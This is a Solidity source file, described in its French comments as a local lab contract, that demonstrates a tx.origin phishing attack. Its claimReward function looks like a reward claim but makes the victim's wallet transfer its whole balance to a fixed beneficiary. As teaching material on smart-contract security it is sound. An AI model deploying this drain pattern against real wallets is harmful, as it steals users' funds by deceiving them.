// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface ITransferFunds {
    function transferFunds(address payable to, uint256 amount) external;
}

/// @notice Contrat intermédiaire de LABORATOIRE (Anvil / Forge local uniquement).
/// @dev L'owner croit réclamer une récompense ; l'appel vise en fait son wallet.
contract TxOriginIntermediary {
    ITransferFunds public immutable target;
    address payable public immutable beneficiary;

    constructor(address target_, address payable beneficiary_) {
        target = ITransferFunds(target_);
        beneficiary = beneficiary_;
    }

    function claimReward() external {
        target.transferFunds(beneficiary, address(target).balance);
    }
}
